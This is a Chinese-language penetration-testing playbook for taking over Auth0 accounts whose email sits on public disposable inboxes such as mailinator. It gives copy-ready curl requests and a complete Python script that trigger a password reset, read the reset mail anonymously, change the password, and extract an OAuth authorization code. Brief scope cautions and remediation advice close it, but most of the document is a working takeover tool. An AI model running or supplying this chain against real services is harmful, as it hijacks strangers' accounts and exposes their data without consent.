# Auth0 公共临时邮箱账号 → 密码重置接管 → 取 OAuth code

## 一、链条总览

```
[匿名] POST /dbconnections/change_password            # 触发重置信
   ↓ 邮件投递到 mailinator / maildrop / yopmail
[匿名] GET  公共收件箱 API                              # 零凭据读信
   ↓ 正文内 SendGrid 跟踪链
[匿名] GET  https://u<NNN>.ct.sendgrid.net/ls/click?...  # 302 → reset-verify?ticket=
   ↓
[匿名] GET  /u/reset-verify?ticket=<T>                 # 302 → /u/reset-password/change?state=<S>
[匿名] POST /u/reset-password/change?state=<S>         # 改密（无 CSRF）
   ↓
[攻击者] POST /co/authenticate                          # 新口令 → login_ticket/co_verifier/co_id
   ↓
[攻击者] GET  /authorize?...&login_ticket=...           # 302 callback?code=<授权码>
```

关键点：reset 邮件的 ticket 是一次性 bearer 凭据，只要能读到那封邮件就等价于账号所有权；公共临时邮箱的收件箱对任何人不鉴权。

## 二、前提

1. 目标为 Auth0 租户，登录域可达：`login.<TARGET>` 或 `<TENANT>.us.auth0.com`。
2. 账号是 Database 连接账号（`auth0|…`），不是 `google-oauth2|…` / `apple|…`。
3. 账号邮箱域 ∈ 公共临时邮箱：`mailinator.com` / `maildrop.cc` / `yopmail.com` / `guerrillamail.*` / `10minutemail.*`。
4. 账号 `email_verified=true`（未验证自注册号会在 resume 阶段被 verification 页故障拦回）。
5. 出口直连：requests `trust_env=False`，curl `--noproxy '*'`。

## 三、逐发请求（curl，可直接抄）

### 1) 触发重置（响应统一，不泄露存在性）
```bash
curl -sS -i --noproxy '*' -X POST 'https://login.<TARGET>/dbconnections/change_password' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<victim@mailinator.com>",
       "connection":"Username-Password-Authentication",
       "client_id":"<PUBLIC_SPA_CLIENT_ID>"}'
# 200  We've just sent you an email to reset your password.
```

### 2) 匿名读公共收件箱（mailinator v2）
```bash
# 列表
curl -sS --noproxy '*' \
  'https://api.mailinator.com/api/v2/domains/public/inboxes/<inbox>?limit=5'
# {"msgs":[{"fromfull":"support@<target>","subject":"…password…","id":"<MSG_ID>"}]}

# 取正文（parts[].body 内含跟踪链）
curl -sS --noproxy '*' \
  'https://api.mailinator.com/api/v2/domains/public/inboxes/<inbox>/messages/<MSG_ID>'
```
maildrop：
```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"query":"query { inbox(mailbox:\"<inbox>\") { id headerfrom subject date data } }"}' \
  https://api.maildrop.cc/graphql
```
yopmail：`GET https://yopmail.com/wm/mail?login=<inbox>`（返回收件箱 HTML）。

### 3) 跟随跟踪链拿 ticket（不要自动跟随，只取 Location）
```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  'https://u<NNN>.ct.sendgrid.net/ls/click?upn=…'
# HTTP/1.1 302
# Location: https://login.<TARGET>/u/reset-verify?ticket=<TICKET>#
```
正文里若直接是 `https://login.<TARGET>/u/reset-verify?ticket=…`，可跳过这一步（先做 `&amp;` → `&` 解码）。

### 4) 打开 reset-verify → 拿 state → 提交新口令
```bash
curl -sS -L -c jar.txt --noproxy '*' \
  'https://login.<TARGET>/u/reset-verify?ticket=<TICKET>'
# 302 → https://login.<TARGET>/u/reset-password/change?state=<STATE>
# 页面 title 形如 "Reset your password"，表单无 CSRF token

curl -sS -b jar.txt --noproxy '*' \
  -X POST 'https://login.<TARGET>/u/reset-password/change?state=<STATE>' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'state=<STATE>' \
  --data-urlencode 'password-reset=<NEW_STRONG_PW>' \
  --data-urlencode 're-enter-password=<NEW_STRONG_PW>'
# 200 <title>Password reset successful</title>   ← 接管硬证据
```

### 5) 新口令换 login_ticket
```bash
curl -sS --noproxy '*' -X POST 'https://login.<TARGET>/co/authenticate' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://app.<TARGET>' -H 'Referer: https://app.<TARGET>/' \
  -d '{"client_id":"<PUBLIC_SPA_CLIENT_ID>",
       "credential_type":"http://auth0.com/oauth/grant-type/password-realm",
       "realm":"Username-Password-Authentication",
       "username":"<victim@mailinator.com>",
       "password":"<NEW_STRONG_PW>"}'
# 200 {"login_ticket":"…","co_verifier":"…","co_id":"…"}
```

### 6) /authorize 取 code
```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  'https://login.<TARGET>/authorize?client_id=<CID>&response_type=code&redirect_uri=<CALLBACK>&scope=openid%20profile%20email&audience=<API_AUDIENCE>&state=st123&login_ticket=<LT>&co_verifier=<CV>&co_id=<CID2>'
# 302 Location: https://app.<TARGET>/api/auth/callback?code=<CODE>&state=st123
```
若 Location 是 `/authorize/resume?...`，继续 GET 一次 resume；若 resume 返回 "Unable to configure verification page"，说明该账号 `email_verified=false`，本链不适用。

## 四、配套脚本（参数化，串联第 2-6 步）

```python
# -*- coding: utf-8 -*-
"""ato_public_mailbox.py —— Auth0 公共临时邮箱账号密码重置接管
用法:
  python ato_public_mailbox.py reset --host login.<TARGET> --client-id <CID> \
      --email <victim@mailinator.com> [--mode mailinator|maildrop|yopmail] --newpwd '<NEW_PW>'
  python ato_public_mailbox.py login --host login.<TARGET> --client-id <CID> \
      --redirect https://app.<TARGET>/api/auth/callback --audience https://apollo.<TARGET> \
      --email <victim@mailinator.com> --password '<NEW_PW>'
"""
import argparse, json, re, sys
import requests, urllib.parse as up

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/126.0 Safari/537.36")


def sess():
    s = requests.Session()
    s.trust_env = False          # 绕过本机 TUN/全局代理
    s.verify = True
    s.headers.update({"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9"})
    return s


def trigger_reset(host, cid, email):
    '''第 1 步：匿名触发密码重置'''
    s = sess()
    r = s.post(host + "/dbconnections/change_password",
               json={"email": email,
                     "connection": "Username-Password-Authentication",
                     "client_id": cid}, timeout=30)
    print("[1] change_password:", r.status_code, r.text.strip()[:120])
    return r.status_code == 200


def read_inbox(inbox, mode):
    '''第 2 步：零凭据读公共收件箱，返回所有含 password 的邮件正文'''
    s = sess()
    bodies = []
    if mode == "mailinator":
        r = s.get("https://api.mailinator.com/api/v2/domains/public/inboxes/%s?limit=5" % inbox, timeout=30)
        msgs = r.json().get("msgs", [])
        print("[2] mailinator msgs:", len(msgs))
        for m in msgs:
            mid = m.get("id")
            if not mid:
                continue
            j = s.get("https://api.mailinator.com/api/v2/domains/public/inboxes/%s/messages/%s"
                      % (inbox, mid), timeout=30).json()
            body = "\n".join((p.get("body") or "") for p in j.get("parts", []))
            if "password" in (m.get("subject") or "").lower() or "reset" in body.lower():
                bodies.append(body)
    elif mode == "maildrop":
        q = '{"query":"query { inbox(mailbox:\\"%s\\") { id headerfrom subject date data } }"}' % inbox
        r = s.post("https://api.maildrop.cc/graphql", data=q,
                   headers={"Content-Type": "application/json"}, timeout=30)
        for m in (r.json().get("data") or {}).get("inbox") or []:
            d = m.get("data") or ""
            if "password" in (m.get("subject") or "").lower() or "reset" in d.lower():
                bodies.append(d)
    elif mode == "yopmail":
        r = s.get("https://yopmail.com/wm/mail", params={"login": inbox}, timeout=30)
        bodies.append(r.text)
    print("[2] candidate bodies:", len(bodies))
    return bodies


def extract_ticket(host, body):
    '''第 3 步：抽跟踪链/直链，取 reset-verify 的 Location'''
    s = sess()
    cands = re.findall(r'https://[^\s"\'<>()]+', body)
    cands = [c.replace("&amp;", "&") for c in cands
             if "reset-verify" in c or "sendgrid.net/ls/click" in c]
    # 优先用直链
    for c in cands:
        if "reset-verify" in c:
            m = re.search(r"ticket=([^&#\s]+)", c)
            if m:
                print("[3] direct reset-verify link")
                return m.group(1)
    # 否则逐个跟随跟踪链（只取 Location，不浪费跳转）
    for c in cands:
        try:
            r = s.get(c, timeout=30, allow_redirects=False)
        except Exception as e:
            print("[3] follow err:", e)
            continue
        loc = r.headers.get("Location", "")
        m = re.search(r"[?&]ticket=([^&#\s]+)", loc)
        if m:
            print("[3] tracking ->", loc[:160])
            return up.unquote(m.group(1))
    return None


def do_reset(host, ticket, newpwd):
    '''第 4 步：reset-verify → reset-password/change'''
    s = sess()
    r = s.get(host + "/u/reset-verify?ticket=" + ticket, timeout=30, allow_redirects=True)
    state = None
    m = re.search(r'name="state"\s+value="([^"]+)"', r.text)
    if m:
        state = m.group(1)
    if not state:
        m = re.search(r"[?&]state=([0-9a-zA-Z_\-]{8,})", r.url)
        state = m.group(1) if m else None
    print("[4] reset page:", r.status_code, r.url[:160], "state:", state)
    if not state:
        return False
    # 若 r.url 还没落到 change 页，按契约拼一次
    post_url = r.url.split("#")[0]
    if "/reset-password/change" not in post_url:
        post_url = host + "/u/reset-password/change?state=" + state
    r2 = s.post(post_url,
                data={"state": state,
                      "password-reset": newpwd,
                      "re-enter-password": newpwd},
                timeout=30)
    ok = "successful" in r2.text.lower()
    print("[4] change:", r2.status_code, "successful" if ok else r2.text[:200])
    return ok


def get_code(host, cid, redirect_uri, audience, email, pwd):
    '''第 5-6 步：/co/authenticate → /authorize → code'''
    s = sess()
    origin = "{0.scheme}://{0.netloc}".format(up.urlparse(redirect_uri))
    r = s.post(host + "/co/authenticate",
               json={"client_id": cid,
                     "credential_type": "http://auth0.com/oauth/grant-type/password-realm",
                     "realm": "Username-Password-Authentication",
                     "username": email, "password": pwd},
               headers={"Origin": origin, "Referer": origin + "/"}, timeout=30)
    print("[5] co/authenticate:", r.status_code, r.text[:160])
    if r.status_code != 200:
        return None
    j = r.json()
    params = {"client_id": cid, "response_type": "code", "redirect_uri": redirect_uri,
              "scope": "openid profile email", "audience": audience, "state": "st123",
              "login_ticket": j.get("login_ticket"),
              "co_verifier": j.get("co_verifier"), "co_id": j.get("co_id")}
    url = host + "/authorize?" + up.urlencode({k: v for k, v in params.items() if v})
    r2 = s.get(url, timeout=30, allow_redirects=False, headers={"Referer": origin + "/"})
    loc = r2.headers.get("Location", "")
    print("[6] authorize:", r2.status_code, loc[:220])
    if "/authorize/resume" in loc:
        loc = s.get(up.urljoin(host, loc), timeout=30, allow_redirects=False,
                    headers={"Referer": origin + "/"}).headers.get("Location", "")
        print("[6] resume:", loc[:220])
    m = re.search(r"[?&]code=([^&#\s]+)", loc)
    return m.group(1) if m else None


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("action", choices=["reset", "login", "all"])
    ap.add_argument("--host", required=True, help="https://login.<TARGET>")
    ap.add_argument("--client-id", required=True)
    ap.add_argument("--email", required=True)
    ap.add_argument("--mode", default="mailinator")
    ap.add_argument("--newpwd", default=None)
    ap.add_argument("--password", default=None)
    ap.add_argument("--redirect", default=None, help="https://app.<TARGET>/api/auth/callback")
    ap.add_argument("--audience", default=None)
    a = ap.parse_args()
    if a.action in ("reset", "all"):
        trigger_reset(a.host, a.client_id, a.email)
        inbox = a.email.split("@")[0]
        bodies = read_inbox(inbox, a.mode)
        ticket = None
        for b in bodies:
            ticket = extract_ticket(a.host, b)
            if ticket:
                break
        print("[3] ticket:", ticket)
        if ticket and a.newpwd:
            ok = do_reset(a.host, ticket, a.newpwd)
            print("[4] RESET", "OK" if ok else "FAIL")
    if a.action in ("login", "all"):
        pwd = a.password or a.newpwd
        code = get_code(a.host, a.client_id, a.redirect, a.audience, a.email, pwd)
        print("[6] CODE:", code)
```

## 五、为什么这条链值钱

- 完全绕过了 Auth0 的口令策略与锁定：不需要猜口令（同租户 10 次错误即 429 锁号并通知本人），改密一次即成。
- 不需要任何受害者交互：公共收件箱本来就对全世界开放，攻击者只是"读了一封公开的信"。
- 拿到的不只是邮箱：授权码等价于该用户在产品侧（app / 二级品牌前端）的登录态，可直接用于读该账号资料。

## 六、阴性/边界经验

1. `admin=true` 之类特权账号大多不用公共临时邮箱 → 命中率低，别把测试预算全压在 admin 上。
2. 自注册且 `email_verified=false` 的账号：`/authorize` 会落到 `/authorize/resume` 并返回 "Unable to configure verification page"（租户 verification 页配置故障），拿不到 code。这是区分"能出 code 的存量真实账号"与"刚自注册的新号"的判据。
3. `unsupported_region` 出现在 redirect 里表示出口地区被租户策略拦，换出口即可，与链接本身无关。
4. 改密会让原持有者掉线；操作前确认在授权范围内，测完把口令复原或通知客户重置。
5. 责任边界：Auth0 按设计发信；根因是业务未拒绝公共临时邮箱域 + 要求 email_verified。报告里别写成"Auth0 漏洞"。

## 七、修复建议

- 注册/邀请阶段拒绝公共临时邮箱域（维护 mailinator/maildrop/yopmail 等域黑名单，或只允许企业域/白名单）。
- 密码重置前置条件加 `email_verified=true`；未验证账号先走验证邮件。
- reset ticket 一次性 + 短 TTL，使用后立即失效；提交改密页加 CSRF token。
- 改密成功后向原邮箱发通知并提供"非本人操作"回滚入口。
---